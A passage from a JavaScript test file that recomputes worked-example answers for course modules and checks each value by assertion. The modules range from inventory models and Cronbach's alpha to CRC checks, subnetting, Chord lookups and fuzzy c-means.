  const mc = G('markov-chains'); eq('aor brand steady state', mc.pi, [0.45, 0.35, 0.2]); close('aor weather steady 4/7', mc.w, 4 / 7, 1e-4); eq('aor first passage 1/0.3, recurrence 7/3', mc.fp, [3.333, 2.333]); close('aor absorbing N11 = 1/0.85', O.absorbing(D.student.P, D.student.T, D.student.Ab).N[0][0], 1 / 0.85, 1e-9); close('aor P(graduate)', mc.B, (0.75 / 0.85) * (0.8 / 0.9), 1e-4);
  { const pi = O.steady(D.brand.P), back = O.vecMat(pi, D.brand.P); eq('aor πP = π', back.map(v => +v.toFixed(9)), pi.map(v => +v.toFixed(9))); }
  const co = G('classical-optimisation'); eq('aor Hessian test', co.cubic, [[-9, 'saddle point'], [27, 'minimum']]); eq('aor Lagrange 9,9,9 λ = 18', co.qp, [[9, 9, 9], 18]); close('aor KKT λ = 16/6.5', co.kkt[1], +(16 / 6.5).toFixed(4), 1e-9); eq('aor dispatch λ = 8.5, 400/250/150 (Saadat)', co.dispatch, [8.5, [400, 250, 150]]);
  const iv = G('inventory-models'); eq('aor EOQ 300, 18 orders, Rs 9000', iv.eoq, [300, 18, 9000, 9750]); eq('aor discount best Q', iv.disc, [4000, 58140]); close('aor backorder Q', iv.short[0], Math.sqrt(54000), 0.01); close('aor EBQ', iv.ebq, Math.sqrt(14e6 / 0.9), 0.1); close('aor safety stock 1.645σ', iv.ss, 493.5, 0.1); eq('aor newsvendor bread', iv.bread, [0.4286, 28]); close('aor newsvendor fish', iv.fish, 500 + 0.6745 * 50, 0.1);
  const ms = G('monte-carlo-simulation'); eq('aor RN intervals', ms.iv, [[0, 1], [2, 7], [8, 17]]); eq('aor ferry exact expectations', ms.ferry, [0.51, 1.51, true, true]); eq('aor (Q, R) best near EOQ', ms.qr, [70, 10]);
  const rp = G('replacement-analysis'); eq('aor replace after 6 years at 2900', rp.avg, [6, 2900]); eq('aor discounted W min at 5 years', rp.disc[0], 5); eq('aor group every 2 weeks $510 vs $597', [rp.group[0], rp.group[1], rp.group[2], rp.group[3]], [2, 510, 597, 3.35]);
  const sq = G('job-sequencing'); eq('aor Johnson = brute-force optimum 30', sq.johnson, ['J2J4J3J5J1', 30, 30, 45]); eq('aor 3-machine reduction optimal', sq.j3, [true, 51, 51]); eq('aor SPT minimises mean flow', Math.min(...sq.single.map(r => r[1])), sq.single[1][1]);
  const da = G('decision-analysis'); eq('aor criteria picks', da.pick, [0, 3, 1, 0, 1, 1]); eq('aor EMV', da.emv, [50, 57, 42.5, 30]); eq('aor EVPI = min EOL', da.evpi, 33); eq('aor EVSI', da.evsi, [0.64, 31, 11, 0.4825, 22.8]);
}

// --- Organisational behaviour: survey, fit, affect, bias and group arithmetic, recomputed independently ---
{
  const G = id => VCS.content[id].G().verify, O = VCS.ob;
  const fd = G('org-behaviour-foundations'); eq('ob absenteeism 5%, turnover 12% and 7.2%', [fd.abs, fd.tov, fd.t18], [5, 12, 7.2]);
  const ja = G('job-attitudes'); eq('ob facet scores with reverse keys', ja.facets, [4.333, 2.333, 2, 4, 4.667]); close('ob weighted gap', ja.gap, 0.3 * 0.33 - 0.25 * 1.67 - 0.15 * 1 + 0 + 0.15 * 0.67, 1e-4);
  { const X = O.ALPHA_DATA, k = 3, v = a => { const m = a.reduce((s, x) => s + x, 0) / a.length; return a.reduce((s, x) => s + (x - m) ** 2, 0) / (a.length - 1); }; const iv = [0, 1, 2].map(j => v(X.map(r => r[j]))).reduce((a, b) => a + b, 0), tv = v(X.map(r => r[0] + r[1] + r[2])); close('ob Cronbach alpha', ja.alpha, k / (k - 1) * (1 - iv / tv), 1e-4); }
  eq('ob EVLN quadrants', ja.ev, ['Voice', 'Exit', 'Loyalty', 'Neglect']);
  const pv = G('personality-values-work'); eq('ob MBTI ENTP', pv.type, 'ENTP'); eq('ob Holland congruence', pv.fits, [15, 13, 3, 7, 11]); eq('ob IRC vs SEA = 5', pv.sea, 5); eq('ob situation strength', [pv.weak, pv.strong], [0.76, 0.34]);
  close('ob Hofstede US–Japan', pv.dists[0], Math.hypot(14, 45, 33, 46), 0.01);
  const em = G('emotions-moods-work'); eq('ob PANAS 19/9', [em.pa, em.na], [19, 9]); { let m = 0; O.EVENTS.forEach(e => { m = 0.7 * m + 0.3 * e[2]; }); close('ob mood EWMA end of day', em.mood[em.mood.length - 1], m, 1e-4); } eq('ob dissonance surface 7.6, deep 3.04, full 0', [em.surface, em.deep, em.full], [7.6, 3.04, 0]);
  const pa = G('perception-attribution'); eq('ob Kelley verdicts', pa.at, ['Internal', 'External', 'External', 'Internal']); eq('ob anchoring 380/220', [pa.hi, pa.lo], [380, 220]); eq('ob loss aversion rejects +110/−100', pa.g[2], false); close('ob prospect value', pa.g[1], 0.5 * Math.pow(110, 0.88) - 0.5 * 2.25 * Math.pow(100, 0.88), 1e-3);
  { const f = w => 0.5 * Math.pow(w, 0.88) - 0.5 * 2.25 * Math.pow(100, 0.88); eq('ob break-even win 252', [f(251) <= 0, f(252) > 0, pa.be], [true, true, 252]); }
  close('ob unbiased belief 3 for / 5 against', pa.b1, 1 / (1 + 1 / (1.5 * Math.pow(2, -2))), 1e-4); eq('ob escalation → stop', pa.esc, 'Stop');
  const gb = G('group-behaviour'); eq('ob Ringelmann outputs', [gb.l3, gb.l8], [2.55, [3.92, 4.08]]); eq('ob links', gb.links, [10, 28, 66]); eq('ob NGT winner mentoring', [gb.ngt, gb.win], [[9, 18, 7, 16], 2]);
  close('ob Condorcet n=5 p=.6', gb.m5, 10 * 0.6 ** 3 * 0.4 ** 2 + 5 * 0.6 ** 4 * 0.4 + 0.6 ** 5, 1e-4); close('ob Condorcet symmetry', gb.m5 + gb.w5, 1, 1e-4); eq('ob faultlines 3 vs 1', gb.fl, [3, 1]);
  const wt = G('work-teams'); eq('ob team effectiveness', wt.e, [0.65, 0.7167, 0.6667, 0.6767, 'context']); eq('ob min agreeableness', [wt.c[2], wt.badA], [3.5, 2]); eq('ob size peak 7 (1.075/0.15)', [wt.best, Math.round(1.075 / 0.15)], [7, 7]); eq('ob conflict inverted U', wt.cf, [0.64, 1]);
}

// --- Distributed systems: availability, retries, clocks, elections, quorums, Chord, DNS and commit, recomputed independently ---
{
  const G = id => VCS.content[id].G().verify;
  const f = G('ds-foundations'); close('ds chain 0.999^3', f.s3, 0.997003, 1e-6); close('ds replicas 1-0.01^3', f.r3, 0.999999, 1e-7); close('ds 3 of 5 at 0.9', f.q, 10 * 0.729 * 0.01 + 5 * 0.6561 * 0.1 + 0.59049, 1e-4); eq('ds longest 0.99 chain >= 0.9', [f.n, 0.99 ** 10 >= 0.9, 0.99 ** 11 < 0.9], [10, true, true]);
  const r = G('rpc-gossip'); close('ds reply within 3 tries', r.a.pReply, 1 - 0.19 ** 3, 1e-4); close('ds at-least-once executions', r.a.atLeastOnce, 0.9 * (1 + 0.19 + 0.0361), 1e-4); close('ds at-most-once ran', r.a.atMostOnce, 0.999, 1e-6);
  { let s = 0.5; for (let i = 0; i < 1000; i++) s = Math.exp(-2 * (1 - s)); close('ds rumour k=1 residue', r.ru[0], s, 1e-4); } eq('ds push-pull fastest', r.g[2] < r.g[1] && r.g[1] < r.g[0], true);
  const c = G('clock-synchronization'); eq('ds NTP sample 1', [c.one.theta, c.one.delta], [((1063 - 1000) + (1064 - 1031)) / 2, ((1031 - 1000) - (1064 - 1063)) / 2]); eq('ds NTP min-delay pick', [c.bi, c.best], [1, ((2055 - 2000) + (2056 - 2013)) / 2]);
  eq('ds Berkeley adjustments', c.b, [185 - 180, 185 - 205, 185 - 170]); eq('ds Berkeley outlier excluded', c.bo[3], 185 - 240); eq('ds resync interval', c.rs, 0.001 / 2e-5); eq('ds Cristian', c.cr, 510);
  const l = G('logical-clocks'); eq('ds Lamport stamps', l.L, [1, 1, 2, 3, 4, 5, 5, 6, 7]); eq('ds vector stamps', l.V, ['100', '001', '200', '210', '220', '222', '230', '223', '323']); eq('ds f || i', l.conc.includes('fi'), true); eq('ds total order', l.total, 'agbdefhic'); eq('ds drift jumps 56->61, 54->70', l.adj, [[1, 7, 56, 61], [0, 9, 54, 70]]); eq('ds causal delivery', l.cd, [false, true, false]);
  const e = G('election-distributed-mutex'); eq('ds bully n=8 crash 8 start 4', e.b1, [3 + 2 + 1 + 4, 3 + 2 + 1, 6, 7]); eq('ds bully 6 & 4 crash, 1 starts', e.b2, [5 + 4 + 3 + 1, 3 + 2 + 1, 3, 5]); eq('ds bully worst case n=8', e.b3, 28 + 28 + 7); eq('ds ring totals', [e.r1, e.r2], [[7, 12], [5, 8]]); eq('ds Ricart-Agrawala order', e.ra, [0, 1, 2]);
  const q = G('cap-quorums'), bn = (n, k) => { let x = 1; for (let i = 1; i <= k; i++) x = x * (n - k + i) / i; return x; };
  q.cfg.forEach(([N, R, W, ok, st]) => { eq(`ds quorum (${N},${R},${W}) validity`, ok, R + W > N && 2 * W > N); close(`ds stale (${N},${R},${W})`, st, bn(N - W, R) / bn(N, R), 1e-4); });
  close('ds majority 3 of 5 at .95', q.av[0], 10 * 0.95 ** 3 * 0.05 ** 2 + 5 * 0.95 ** 4 * 0.05 + 0.95 ** 5, 1e-4); eq('ds partition 3|2', [q.sp.left, q.sp.right], [true, false]);
  const p = G('p2p-dht'), N = [1, 4, 9, 11, 14, 18, 20, 21, 28], sc = k => N.find(x => x >= k % 32) ?? N[0];
  eq('ds Chord fingers of 1', p.ft, [2, 3, 5, 9, 17].map(sc)); eq('ds Chord fingers of 18', p.ft18, [19, 20, 22, 26, 34].map(sc)); eq('ds lookup 26 ends at succ(26)', p.l1[p.l1.length - 1], sc(26)); eq('ds lookup 12 ends at succ(12)', p.l2[p.l2.length - 1], sc(12)); eq('ds flood bound d=4 TTL3', p.tb, 4 + 4 * 3 + 4 * 9);
  eq('ds tit-for-tat top 4', p.u[0], [2, 4, 0, 3]); eq('ds rarest piece', p.rp, 1);
  const n = G('naming-dns-cdn'); eq('ds iterative / recursive', n.r, [2 * (80 + 90 + 95 + 100), 2 * (80 + 30 + 20 + 10)]); close('ds cached lookup', n.c, 0.8 * 2 + 0.2 * 120, 1e-9); eq('ds CDN redirect', n.cd, [1, 15, 135]);
  const t = G('distributed-commit'); eq('ds serial balances', [t.lu.serial.A, t.lu.serial.B, t.lu.serial.C], [100 - 20, 242, 300 - 22]); eq('ds lost update', t.lu.lost, 22); eq('ds precedence cycle', t.bad, false); eq('ds 2PL checks', t.l, [true, false]); eq('ds 2PC outcomes', t.p, ['GLOBAL_COMMIT', 12, 'GLOBAL_ABORT', 'blocked']);
  const d = G('distributed-file-systems'); eq('ds NFS validity', d.v, [[true, false], [true, true], [false, true]]); eq('ds GFS 1000 MB', d.g, [Math.ceil(1000 / 64), 3 * Math.ceil(1000 / 64), 3000, 1000 - 15 * 64]); eq('ds access models', d.am, [12, 200, 100, 100]);
}

// --- Big data analytics: transfer and scan arithmetic, column I/O and encodings, graph hops, histogram splits, pipelines, BM25 and data quality, recomputed independently ---
{
  const G = id => VCS.content[id].G().verify;
  const f = G('big-data-analytics-foundations'); eq('bda 1 TB over 10 Gb/s', f.t1, 8e12 / 1e10); close('bda 1 PB days', f.tp, 8e15 / 1e10 / 86400, 0.01); close('bda scan days', f.s1, 1e6 / 86400, 0.01); eq('bda disks 1 PB x3', f.m, 3000);
  const c = G('columnar-storage'); eq('bda row vs col GB', [c.row, c.col, c.col2], [10, 1, 1]); eq('bda per block', c.pb, [128, 2048]); eq('bda RLE', c.rle, [[1, 4], [0, 3], [1, 6], [0, 3]]); eq('bda dict bits', c.dict[0], 2); eq('bda zone skip', c.skip, [true, true, false, false, true]);
  const g = G('graph-databases'); eq('bda 2 hops from Ana', g.h2, [3, 4, 5]); eq('bda recommend Eli first', g.rec[0], [4, 2]); eq('bda native 3 hops', g.c3[0], 50 + 2500 + 125000); close('bda relational 3 hops', g.c3[1], 127550 * Math.log2(1e6), 1);
  const s = G('scaling-ml-big-data'); { const GL = 7.8 + 3.2, GR = -2.8 - 8.2; close('bda hist gain', s.best[2], 0.5 * (GL * GL / 6 + GR * GR / 6 - 0), 1e-3); } eq('bda hist sums', s.H, [3, 2, 2, 3]); eq('bda GOSS weight', s.goss[2], 4); eq('bda PS traffic', s.ps, 2 * 8 * 4e8); close('bda ring per worker', s.ring, 2 * 7 / 8 * 4e8, 1); close('bda epoch 8 workers', s.t8, 125 + 100 * 2 * 7 / 8 * 4e8 / 1e10, 1e-6);
  const p = G('spark-mllib-pipelines'); eq('bda NB predictions', p.p, ['pop', 'country']); eq('bda scaler mean', p.mu, [2, 30]); close('bda scaler sd', p.sd[1], Math.sqrt((400 + 100 + 900) / 2), 1e-3); eq('bda CV fits', p.fits, 3 * 6 + 1);
  const r = G('search-engines-solr'); close('bda idf android', r.idf[0], Math.log(1 + 3.5 / 3.5), 1e-4); close('bda idf engineer', r.idf[1], Math.log(1 + 1.5 / 5.5), 1e-4); eq('bda fq page', [r.found, r.page], [3, [4, 1]]); eq('bda facets', r.facets, [['Colombo', 3], ['Kandy', 2], ['Galle', 1]]); eq('bda shard merge', r.merged, [[1, 3.2], [6, 3]]);
  const d = G('data-quality-governance'); close('bda completeness state', d.comp[3], 3 / 7, 1e-4); close('bda uniqueness', d.uniq, 6 / 7, 1e-4); close('bda validity', d.valid, 5 / 7, 1e-4); close('bda consistency', d.cons, 1 / 3, 1e-4); eq('bda k l', d.k, [3, 3, 2]); eq('bda raw k', d.rawk, 1);
}
// --- Human resource management: commitment index, Markov headcount, yield pyramid, rater statistics, training ROI, reward allocation, risk and injury rates, strike notice and statutory contributions, recomputed independently ---
{
  const G = id => VCS.content[id].G().verify;
  const f = G('hrm-foundations'); eq('hrm commitment index', f.c, [3, 2, 0.6]); eq('hrm all/none', [f.all, f.none], [1, 0]);
  const p = G('hr-planning-job-design'); close('hrm markov eng', p.next[0], 60 * 0.7, 0.06); close('hrm markov senior', p.next[1], 60 * 0.15 + 25 * 0.75, 0.06); close('hrm markov mgr', p.next[2], 25 * 0.1 + 10 * 0.85, 0.06); close('hrm exits', p.exits, 0.15 * 95, 0.06);
  const r = G('recruitment-selection'); eq('hrm pyramid', r.pyr, [8 / 0.8 / 0.4 / 0.5 / 0.25, 8 / 0.8 / 0.4 / 0.5, 8 / 0.8 / 0.4, 8 / 0.8, 8]); close('hrm selection ratio', r.sr, 8 / 200, 1e-9);
  { const W = [0.4, 0.2, 0.2, 0.2], S = [[8, 6, 7, 9], [9, 5, 6, 6], [7, 9, 8, 8]].map(c => c.reduce((s, v, k) => s + v * W[k], 0)); S.forEach((v, k) => close('hrm weighted ' + k, r.scores[k], v, 0.01)); }
  const pm = G('performance-management');
  [[5, 5, 4, 5, 4, 5], [3, 3, 3, 3, 3, 3], [2, 4, 3, 5, 1, 4], [1, 2, 1, 2, 1, 2]].forEach((x, k) => { const m = x.reduce((s, v) => s + v, 0) / x.length, sd = Math.sqrt(x.reduce((s, v) => s + (v - m) ** 2, 0) / x.length); close('hrm rater mean ' + k, pm.raters[k][0], m, 0.006); close('hrm rater sd ' + k, pm.raters[k][1], sd, 0.006); });
  eq('hrm pairs', pm.pairs, 6 * 5 / 2); close('hrm 360', pm.d360, 4 * 0.4 + 3.5 * 0.25 + 4.5 * 0.2 + 4.8 * 0.05 + 3.8 * 0.1, 0.006); close('hrm mbo', pm.mbo, 30 * 1.1 + 30 * 0.75 + 20 + 20 * 2 / 3, 0.006);
  const t = G('hr-development-training'); eq('hrm pre/post', [t.pre, t.post, t.gain], [50, 73, 23]); close('hrm norm gain', t.norm, 23 / 50, 1e-9); eq('hrm cost', t.cost, 150000 + 300000 + 50000 + 400000 + 100000); close('hrm roi', t.roi, (1500000 - 1000000) / 1000000 * 100, 1e-9);
  const w = G('reward-management'); eq('hrm equity alloc', w.equity, [300000 * 0.5, 300000 * 0.3, 300000 * 0.2]); eq('hrm need alloc', w.need, [50000, 150000, 100000]); eq('hrm equity ratios', [w.self, w.other, w.state], [100000 / 40, 150000 / 50, 'under-reward']);
  const s = G('workplace-health-safety'); eq('hrm risk scores', s.scores, [15, 8, 10, 4, 8]); eq('hrm hours', s.hours, 250 * 45 * 48); close('hrm ltifr', s.ltifr, 6e6 / 540000, 0.006); close('hrm severity', s.sev, 90e6 / 540000, 0.006);
  const i = G('industrial-relations-disputes'); eq('hrm strike day', i.strike, 3 + 21); eq('hrm man-days', [i.md, i.md2], [2000, 3600]);
  const l = G('employment-law-epf-etf'); eq('hrm epf/etf', [l.epfEe, l.epfEr, l.etf, l.take, l.cost], [12000, 18000, 4500, 138000, 172500]);
  { let b = 0; for (let y = 0; y < 10; y++) b = (b + 150000 * 0.2 * 12) * 1.025; eq('hrm epf balance', l.bal, Math.round(b)); }
  eq('hrm gratuity', [l.g, l.gd, l.g4], [180000 / 2 * 12, 14 * 2500 * 8, 0]); eq('hrm surcharge', [l.s2, l.s14], [0.15, 0.3]); eq('hrm hours ok', [l.ok, l.bad], [true, false]);
}
// --- Quality engineering: faulty zero counter, jelly-bean subsumption, prime paths, du-paths, sequencing constraints, scenarios and mutation scores, recomputed independently ---
{
  const G = id => VCS.content[id].G().verify;
  const f = G('testing-foundations-ripr'); { const nz = (a, s) => a.slice(s).filter(v => v === 0).length; eq('qe numZero t1', f.t1, [nz([2, 7, 0], 0), nz([2, 7, 0], 1), false]); eq('qe numZero t2', f.t2, [nz([0, 2, 7], 0), nz([0, 2, 7], 1), true]); eq('qe numZero t3', f.t3, [2, 1]); } close('qe input space', f.space, 2 ** 96, 1e15);
  const a = G('test-automation-tdd'); eq('qe theory combos/runs', [a.combos, a.runs], [9, 2 + 2 + 0]); eq('qe min tests', [a.min, a.exc], [7, 5]);
  const c = G('coverage-criteria-subsumption'); close('qe T2 flavour', c.t2f, 4 / 6, 1e-4); eq('qe T2 colour', c.t2c, 1); eq('qe enum', [c.flav, c.col], [1, (2 ** 2 - 1) * 1 * (2 ** 2 - 1) * 1]); eq('qe subsumes', [c.implied, c.rev], [true, false]);
  const g = G('graph-coverage-prime-paths');
  { // independent prime-path count by brute force over node sequences
    const E = [[1, 2], [1, 3], [2, 3], [3, 4], [3, 5], [4, 7], [5, 7], [5, 6], [6, 5]], adj = (x, y) => E.some(e => e[0] === x && e[1] === y), simple = [];
    const grow = p => { simple.push(p); const l = p[p.length - 1]; if (p.length > 1 && l === p[0]) return; for (let n = 1; n <= 7; n++) if (adj(l, n) && (!p.includes(n) || n === p[0])) grow([...p, n]); };
    for (let n = 1; n <= 7; n++) grow([n]);
    const sub = (q, p) => p.join(',').includes(q.join(',')) && (',' + p.join(',') + ',').includes(',' + q.join(',') + ',');
    const prime = simple.filter(p => !simple.some(o => o.length > p.length && sub(p, o)));
    eq('qe simple paths', g.simple, simple.length); eq('qe prime paths', g.prime, prime.length); eq('qe round trips', g.rt, prime.filter(p => p.length > 1 && p[0] === p[p.length - 1]).length);
  }
  eq('qe indexOf edge pairs', [g.ep, g.met], [6, 6]); eq('qe exercise missing', g.exMiss, [[3, 2, 3], [6, 1, 2]]); eq('qe sidetrip', g.side, [false, true]);
  const d = G('data-flow-coverage'); eq('qe X criteria', d.x, [1, 2, 2 * 2]); eq('qe i criteria', d.i, [2, 2 * 4, 10]); eq('qe s criteria', d.s, [2, 4, 4]); eq('qe toured', [d.ti, d.ts], [10 - 1, 4 - 1]); eq('qe sumEven(3) path length', d.p3, 1 + 4 + 3 + 2 + 2 + 2);
  const s = G('design-spec-coverage'); eq('qe sequencing', s.viol, [[], [4], [1, 4], [3], []]); eq('qe fsm', [s.fe, s.fp], [4, 6]); eq('qe scenarios', [s.s0, s.s1], [2, 6]);
  const m = G('mutation-syntax-testing'); eq('qe grammar', [m.prods, m.terms, m.d4], [6, 5, 6]); eq('qe weak not strong', [m.weak, m.strong], [true, false]); eq('qe scores', m.scores, [3 / 5, 4 / 5, 4 / 5, 1]); eq('qe equivalent', m.eq, 1);
}
// --- Compiler back end: DFA scans and Fibonacci counts, constraint errors, stack-machine runs, Tiny codegen, aliasing and LICM, recomputed independently ---
{
  const G = id => VCS.content[id].G().verify;
  const r = G('regular-grammars-scanners'), re = /^a(b|cd)*$/; eq('cd scans vs regex', r.ok, ['a', 'ab', 'acd', 'abcdb', 'ac', 'b', 'acdd'].map(s => re.test(s))); eq('cd scanners agree', r.agree, true); eq('cd productions', r.prods, 5);
  { let cnt = 0, len6 = 0; const gen = s => { if (s.length > 6) return; if (s.length && re.test(s)) { if (s.length <= 5) cnt++; if (s.length === 6) len6++; } if (s.length < 6) 'abcd'.split('').forEach(c => gen(s + c)); }; gen(''); eq('cd counts ≤5 / =6', [r.c5, r.c6], [cnt, len6]); }
  const c = G('constraint-analysis'); eq('cd constraint errors', c.errs, [0, 1, 1, 1]); eq('cd table/steps', [c.table, c.steps], [3, 1 + 3 + 4 + 1]);
  const s = G('stack-machine-codegen'); eq('cd for-loop code', [s.n, s.out, s.steps, s.steps0, s.out0], [15, [1, 2, 3], 11 * 3 + 8, 11 * 0 + 8, 0]);
  const t = G('tiny-attribute-codegen'); { const out = []; let j = 1; do { out.push(j); j += 2; } while (j !== 7); eq('cd tiny', [t.n, t.out, t.cell, t.back], [12, out, 1, 2]); }
  const o = G('safe-compiler-optimisations'); { let x = 3; x += x; x += x; let c0 = 0; const f = () => ++c0; const a = f() + f(); eq('cd alias/side', [o.alias, o.side], [[true, false, x, 3 + 2 * 3], [a, 2]]); }
  eq('cd passes', o.sizes, [9, 9, 9, 9, 6]); eq('cd licm', o.licm, [100 * 5, 2 + 100 * 3, 99 * 2]);
}

// --- Computer networks: CRC by BigInt polynomial division, stuffing by regex, subnets by bit masks, shortest paths by Floyd-Warshall, Reno and RTO by hand, recomputed independently ---
{
  const G = id => VCS.content[id].G().verify;
  const o = G('osi-layers-encapsulation'); eq('net osi', [o.homeMax, o.offL2, o.protos], [4, 2, 7]); close('net overhead', o.oh, 58 / 1518, 1e-4);
  const f = G('framing-crc');
  { const pmod = (a, g) => { let x = BigInt('0b' + a); const G2 = BigInt('0b' + g), dg = g.length - 1; for (let i = a.length - 1; i >= dg; i--) if ((x >> BigInt(i)) & 1n) x ^= G2 << BigInt(i - dg); return x.toString(2).padStart(dg, '0'); };
    const rem = pmod('110110010111' + '0000', '10011'); eq('net crc rem/frame', [f.rem, f.frame], [rem, '110110010111' + rem]); eq('net crc check', [f.clean, f.flipped], [pmod(f.frame, '10011') === '0000', false]); eq('net stuff', f.stuffed, '0111111111110'.replace(/11111/g, '111110')); }
  const a = G('arq-sliding-window'); eq('net arq sends', a.sends, [6 + 1, 6 + 2, 6 + 1]); close('net util', a.u1, 1 / 7, 1e-4); eq('net util7', a.u7, 1);
  const c = G('csma-cd-ethernet'); eq('net backoff', [c.k, c.max, c.abort], [[1, 2, 10], [2 ** 1 - 1, 2 ** 2 - 1, 2 ** 10 - 1], true]); eq('net minframe', c.mf, Math.ceil(2 * 2500 / 2e8 * 1e7));
  const v4 = G('ipv4-subnetting-cidr');
  { const ip = (192 << 24 >>> 0) + (168 << 16) + (10 << 8) + 77, m = (0xffffffff << 6) >>> 0, net = (ip & m) >>> 0, toS = n => [24, 16, 8, 0].map(s => (n >>> s) & 255).join('.'); eq('net cidr', [v4.net, v4.bcast, v4.hosts], [toS(net), toS((net | ~m) >>> 0), 2 ** 6 - 2]);
    const sizes = [100, 50, 20, 10, 2].map(h => 2 ** Math.ceil(Math.log2(h + 2))); eq('net vlsm prefixes', v4.prefixes, sizes.map(s => 32 - Math.log2(s))); let off = 0; const nets = sizes.map(s => { const n = `192.168.10.${off}`; off += s; return n; }); eq('net vlsm nets', [v4.nets, v4.used], [nets, sizes.reduce((x, y) => x + y, 0)]); }
  const v6 = G('ipv6-addressing'); eq('net v6', [v6.comp, v6.exp, v6.eui, v6.subs], ['2001:db8::ff00:42:8329', '2001:0db8:0000:0000:0000:0000:0000:0001', '21a:2bff:fe3c:4d5e', 2 ** 16]); eq('net v6 hdr', [v6.f, v6.bytes], [[12, 8], [20, 40]]);
  const r = G('routing-rip-ospf');
  { const Ns = 'ABCDE'.split(''), E = [['A', 'B', 2], ['A', 'C', 5], ['B', 'C', 1], ['B', 'D', 4], ['C', 'D', 1], ['C', 'E', 6], ['D', 'E', 2]], D = {}; Ns.forEach(x => { D[x] = {}; Ns.forEach(y => { D[x][y] = x === y ? 0 : Infinity; }); }); E.forEach(([x, y, w]) => { D[x][y] = D[y][x] = w; }); Ns.forEach(k => Ns.forEach(i => Ns.forEach(j => { if (D[i][k] + D[k][j] < D[i][j]) D[i][j] = D[i][k] + D[k][j]; })));
    eq('net DV = Floyd-Warshall', r.A, D.A); eq('net dijkstra order/path', [r.order, r.pathE], ['ABCDE', 'ABCDE']); eq('net count to infinity', r.ciEnd, [16, 16]); }
  const b = G('bgp-inter-as-routing'); eq('net bgp', [b.best, b.bestLat, b.fastest, b.prefs], ['AS1-AS3-AS5', 5 + 30, 5 + 10 + 10 + 5, [200, 200, 100, 100]]);
  const t = G('tcp-congestion-control'); eq('net reno', t.cw, [1, 2, 4, 8, 9, 10, 11, 12, 13, 6 + 3, 10, 11, 12, 1, 2, 4]);
  { let s = 100, v = 50; const rto = [s + 4 * v]; [120, 80, 200].forEach(R => { v = 0.75 * v + 0.25 * Math.abs(s - R); s = 0.875 * s + 0.125 * R; rto.push(+(s + 4 * v).toFixed(2)); }); eq('net rto', t.rto, rto); eq('net nagle/clark', [t.nagle, t.clark], [[4, 10], [false, true]]); }
  const w = G('network-management-wireless'); eq('net wireless', [w.pick, w.ok, w.fcaps], ['Zigbee', 1, 5]); close('net rssi n2', w.d2, 10 ** (20 / 20), 1e-6); close('net rssi n3', w.d3, 10 ** (20 / 30), 1e-3);
}

// --- Fuzzy logic: features and operators recomputed from the raw degrees, composition and closure by max-min Floyd-Warshall (widest paths), FCM centres by the weighted-mean formula and J monotone, Mamdani centroid by the area–centre formula ---
{
  const G = id => VCS.content[id].G().verify, Wm = [0, 0.2, 0.7, 1, 0.6, 0.1], Hm = [0.1, 0.3, 0.5, 0.8, 1, 0.9], Ux = [10, 15, 20, 25, 30, 35], rd = v => Math.round(v * 1e4) / 1e4;
  const a = G('fuzzy-sets-membership');
  eq('fz sets', [a.tri, a.trap, a.support, a.core, a.card, a.cut, a.cut8, a.very, a.veryCard], [0.7, 0.5, Ux.filter((x, i) => Wm[i] > 0), Ux.filter((x, i) => Wm[i] === 1), rd(Wm.reduce((s, v) => s + v)), Ux.filter((x, i) => Wm[i] >= 0.5), [25], 0.49, rd(Wm.reduce((s, v) => s + v * v, 0))]);
  close('fz gauss', a.gauss, Math.exp(-0.5), 1e-4); close('fz somewhat', a.some, Math.sqrt(0.7), 1e-4);
  const b = G('fuzzy-set-operations'), pw = f => Wm.map((v, i) => rd(f(v, Hm[i])));
  eq('fz ops', [b.not, b.max, b.min, b.prod, b.luk, b.ps, b.bs], [Wm.map(v => rd(1 - v)), pw(Math.max), pw(Math.min), pw((x, y) => x * y), pw((x, y) => Math.max(0, x + y - 1)), pw((x, y) => x + y - x * y), pw((x, y) => Math.min(1, x + y))]);
  eq('fz laws', [b.dm, b.cover, b.overlap], [true, Math.min(...Wm.map(v => Math.max(v, 1 - v))), Math.max(...Wm.map(v => Math.min(v, 1 - v)))]); close('fz sugeno', b.sugeno[2], 0.3 / 2.4, 1e-4);
  const c = G('fuzzy-relations-composition'), R = [[0.6, 0.3, 0.8], [0.2, 0.9, 0.5]], S = [[0.5, 0.7], [0.8, 0.1], [0.3, 0.6]];
  { const T = [[0, 0], [0, 0]], P = [[0, 0], [0, 0]]; for (let i = 0; i < 2; i++) for (let k = 0; k < 2; k++) for (let j = 0; j < 3; j++) { T[i][k] = Math.max(T[i][k], Math.min(R[i][j], S[j][k])); P[i][k] = Math.max(P[i][k], R[i][j] * S[j][k]); }
    eq('fz compose', [c.T, c.P.map(r => r.map(rd))], [T, P.map(r => r.map(rd))]); eq('fz proj', [c.px, c.py], [R.map(r => Math.max(...r)), [0, 1, 2].map(j => Math.max(R[0][j], R[1][j]))]);
    const M = [[1, 0.8, 0, 0.1], [0.8, 1, 0.4, 0], [0, 0.4, 1, 0], [0.1, 0, 0, 1]].map(r => r.slice()); for (let k = 0; k < 4; k++) for (let i = 0; i < 4; i++) for (let j = 0; j < 4; j++) M[i][j] = Math.max(M[i][j], Math.min(M[i][k], M[k][j]));
    eq('fz closure = widest paths', c.closure, M); eq('fz props/classes', [c.props, c.classes], [[true, true, false], [[0, 1], [2], [3]]]);
    const A = [0.2, 1, 0.6], B = [0.7, 0.4], Ap = [0, 0.5, 1]; eq('fz CRI', c.Bp, B.map((bv, k) => Math.max(...A.map((av, i) => Math.min(Ap[i], Math.min(av, bv)))))); }
  const d = G('fuzzy-c-means'), X = [[1, 3], [1.5, 3.2], [1.3, 2.8], [3, 1]], u = [0.8, 0.9, 0.7, 0.1];
  { const w = u.map(v => v * v), sw = w.reduce((s, v) => s + v), v1 = [0, 1].map(k => rd(X.reduce((s, x, i) => s + w[i] * x[k], 0) / sw)); eq('fz fcm centre', [d.s, d.V[0]], [rd(sw), v1]);
    const w2 = u.map(v => (1 - v) ** 2), s2 = w2.reduce((s, v) => s + v); eq('fz fcm centre 2', d.V[1], [0, 1].map(k => rd(X.reduce((s, x, i) => s + w2[i] * x[k], 0) / s2)));
    const V = [v1, d.V[1]], dd = (p, q) => Math.hypot(p[0] - q[0], p[1] - q[1]); eq('fz fcm u update', d.u1, X.map(x => rd(1 / (1 + (dd(x, V[0]) / dd(x, V[1])) ** 2)))); eq('fz fcm J falls', d.Jend < d.J1 && d.iters >= 2, true); }
  const e = G('mamdani-fuzzy-inference'), w = [0.4, 0.6, 5 / 7], ar = x => 5 * x * (2 - x), cen = [5, 15, 25];
